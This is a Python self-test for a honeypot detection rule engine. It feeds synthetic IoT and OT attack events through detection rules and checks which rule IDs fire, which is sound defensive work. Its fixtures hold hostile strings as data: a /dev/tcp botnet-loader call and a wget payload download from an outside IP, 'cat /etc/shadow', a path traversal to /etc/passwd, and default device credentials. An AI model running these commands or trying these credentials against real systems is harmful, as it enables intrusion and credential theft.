#!/usr/bin/env python3
"""Rule-engine self-test.

Feeds representative normalized events (one per persona/attack pattern) through
the real engine in `backend/rules/detections.yml` and asserts which rule ids
must fire - and which must stay quiet.

    python scripts/rule_selftest.py            # from the repo root
    python scripts/rule_selftest.py -v         # print every fired rule id

Exit code 0 = every expectation met. Run it after editing rules; it is the
fastest way to catch a rule that a regex change silently disabled.
"""

from __future__ import annotations

import argparse
import sys
from datetime import datetime, timedelta, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "backend"))

from app.parsers import Event, parse_conpot  # noqa: E402
from app.rules import RuleEngine  # noqa: E402

RULES = ROOT / "backend" / "rules" / "detections.yml"


def event(**kw) -> Event:
    base = dict(
        decoy="switch",
        service="http",
        proto="tcp",
        src_ip="192.0.2.10",
        src_port=40000,
        dst_port=80,
        event_type="http.request",
        score=40,
        message="probe",
        ts=datetime.now(tz=timezone.utc),
        raw="selftest",
    )
    base.update(kw)
    return Event(**base)


def fire(engine: RuleEngine, evt: Event, tag: str) -> list[str]:
    return [d["ruleId"] for d in engine.evaluate(evt, f"selftest-{tag}")]


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("-v", "--verbose", action="store_true")
    args = parser.parse_args()

    engine = RuleEngine.load(RULES)
    if engine.error:
        print(f"FAIL  rules did not load: {engine.error}")
        return 1
    print(f"loaded {len(engine.rules)} rules from {RULES.relative_to(ROOT)}\n")

    failures = 0

    def expect(label: str, got: list[str], must: tuple[str, ...], must_not: tuple[str, ...] = ()) -> None:
        nonlocal failures
        missing = [r for r in must if r not in got]
        unexpected = [r for r in must_not if r in got]
        ok = not missing and not unexpected
        if not ok:
            failures += 1
        detail = f"fired={got}" if args.verbose or not ok else ""
        print(f"{'PASS' if ok else 'FAIL'}  {label:44} {detail}")
        if missing:
            print(f"        missing: {missing}")
        if unexpected:
            print(f"        should not fire: {unexpected}")

    # --- cameras / NVR -----------------------------------------------------
    expect(
        "opencanary FTP login with default creds",
        fire(engine, event(decoy="opencanary", service="ftp", dst_port=21,
                           event_type="ftp.login_attempt", username="admin",
                           password="admin", score=92), "oc-ftp"),
        ("IOT-1101",),
    )
    expect(
        "camera HTTP login with default creds",
        fire(engine, event(decoy="camera", service="http", dst_port=80,
                           event_type="http.login", username="root",
                           password="vizxv", score=90), "cam-http"),
        ("IOT-1101",),
    )
    expect(
        "camera RTSP DESCRIBE (discovery only)",
        fire(engine, event(decoy="camera", service="rtsp", dst_port=554,
                           event_type="rtsp.describe", score=40), "cam-describe"),
        ("IOT-1102",),
        ("IOT-1107",),
    )
    expect(
        "camera RTSP PLAY (stream pulled)",
        fire(engine, event(decoy="camera", service="rtsp", dst_port=554,
                           event_type="rtsp.play", score=52), "cam-play"),
        ("IOT-1102", "IOT-1107"),
    )
    expect(
        "camera path traversal attempt",
        fire(engine, event(decoy="camera", service="http", dst_port=80,
                           event_type="http.request",
                           message="HTTP GET /../../etc/passwd", score=48), "cam-lfi"),
        ("IOT-1103",),
    )
    expect(
        "NVR shell credential accepted",
        fire(engine, event(decoy="cowrie", service="ssh", dst_port=22,
                           event_type="login.success", username="root",
                           password="vizxv", score=100), "cowrie-login"),
        ("IOT-1105",),
    )

    # --- switches / routers ------------------------------------------------
    expect(
        "switch CLI command typed",
        fire(engine, event(decoy="switch", service="telnet", dst_port=23,
                           event_type="telnet.command", command="show version",
                           score=70), "sw-cmd"),
        ("IOT-1204",),
    )
    expect(
        "switch privileged mode entered",
        fire(engine, event(decoy="switch", service="telnet", dst_port=23,
                           event_type="telnet.command", command="enable",
                           score=70), "sw-enable"),
        ("IOT-1204", "IOT-1205"),
    )
    expect(
        "router CLI login accepted",
        fire(engine, event(decoy="router", service="telnet", dst_port=23,
                           event_type="telnet.login", username="admin",
                           password="admin", score=96), "rtr-login"),
        ("IOT-1207",),
    )
    expect(
        "router config download in CLI",
        fire(engine, event(decoy="router", service="telnet", dst_port=23,
                           event_type="telnet.command",
                           command="show running-config", score=70), "rtr-cfg"),
        ("IOT-1203", "IOT-1204"),
    )

    # --- OT / MQTT ---------------------------------------------------------
    # A read is normal plant traffic: nothing device-specific may fire. (The
    # generic volume rules can still trip, so only the OT write rule is checked.)
    expect(
        "Modbus read (normal polling)",
        fire(engine, event(decoy="conpot", service="modbus", dst_port=502,
                           event_type="request",
                           message="read holding registers", score=30), "plc-read"),
        (),
        ("IOT-1301",),
    )
    expect(
        "S7comm engineering request",
        fire(engine, event(decoy="conpot", service="s7comm", dst_port=102,
                           event_type="request", score=60), "plc-s7"),
        ("IOT-1303",),
    )
    expect(
        "Modbus coil write",
        fire(engine, event(decoy="conpot", service="modbus", dst_port=502,
                           event_type="write",
                           message="write single coil", score=80), "plc-write"),
        ("IOT-1301",),
    )
    expect(
        "anonymous MQTT connect",
        fire(engine, event(decoy="mosquitto", service="mqtt", dst_port=1883,
                           event_type="mqtt.connect", score=45), "mqtt"),
        ("IOT-1401",),
        ("IOT-1101", "IOT-1207"),
    )

    # --- post-exploitation -------------------------------------------------
    expect(
        "botnet loader command",
        fire(engine, event(decoy="cowrie", service="ssh", dst_port=22,
                           event_type="command.input",
                           command="cat /dev/tcp/45.1.2.3/80", score=85), "cowrie-bot"),
        ("IOT-9002",),
    )
    expect(
        "credential harvesting",
        fire(engine, event(decoy="cowrie", service="ssh", dst_port=22,
                           event_type="command.input",
                           command="cat /etc/shadow", score=60), "cowrie-shadow"),
        ("IOT-9005",),
    )
    expect(
        "payload download",
        fire(engine, event(decoy="cowrie", service="ssh", dst_port=22,
                           event_type="file.download",
                           message="wget http://45.1.2.3/x.sh", score=90),
             "cowrie-dl"),
        ("IOT-9001",),
    )

    # --- parser -> rule integration (real captured frames) ------------------
    import json

    captured = {
        "schema_version": 1,
        "protocol": "modbus",
        "src_ip": "198.51.100.7",
        "src_port": 40001,
        "dst_port": 502,
        "event_type": None,
        "data": {"slave_id": 1, "function_code": 5},
        "request": "b'00020000000601050000ff00'",
        "response": "b'8502'",
    }
    parsed = parse_conpot(json.dumps(captured))
    parser_ok = parsed is not None and parsed.event_type == "write"
    print(f"{'PASS' if parser_ok else 'FAIL'}  conpot frame parsed as write".ljust(50)
          + (f"-> {parsed.event_type}/{parsed.service}/{parsed.score}" if parsed else "-> None"))
    if not parser_ok:
        failures += 1
    if parsed is not None:
        expect("captured Modbus FC5 write is flagged", fire(engine, parsed, "conpot-fc5"), ("IOT-1301",))

    captured_read = dict(captured, data={"slave_id": 1, "function_code": 3},
                         request="b'000400000006010300000002'")
    parsed_read = parse_conpot(json.dumps(captured_read))
    expect("captured Modbus FC3 read stays quiet",
           fire(engine, parsed_read, "conpot-fc3") if parsed_read else ["no-event"],
           (), ("IOT-1301",))

    # --- behavioural threshold --------------------------------------------
    threshold_fired: set[str] = set()
    start = datetime.now(tz=timezone.utc) - timedelta(seconds=60)
    for i in range(8):
        got = fire(engine, event(decoy="cowrie", service="ssh", dst_port=22,
                                 event_type="login.failed", username="admin",
                                 password=f"guess{i}", score=42,
                                 ts=start + timedelta(seconds=i)), f"bf-{i}")
        threshold_fired.update(got)
    expect("8 failed logins in 2 min (brute force)",
           sorted(threshold_fired), ("IOT-0003", "IOT-1106"))

    # --- wildcard semantics ------------------------------------------------
    print("\nmatcher: leading, trailing and middle globs")
    from app.rules import _value_matches  # noqa: PLC0415

    checks = [
        ("*.login_attempt", "ftp.login_attempt", True),
        ("login.*", "login.success", True),
        ("*.login_*", "http.login_failed", True),
        ("login.*", "ftp.login_attempt", False),
        ("telnet.command", "telnet.command", True),
    ]
    for pattern, value, want in checks:
        got = _value_matches(pattern, value)
        ok = got is want
        failures += 0 if ok else 1
        print(f"{'PASS' if ok else 'FAIL'}  {pattern!r:20} vs {value!r:24} -> {got}")

    print(f"\n{'ALL CHECKS PASSED' if not failures else str(failures) + ' CHECK(S) FAILED'}")
    return 0 if not failures else 1


if __name__ == "__main__":
    raise SystemExit(main())
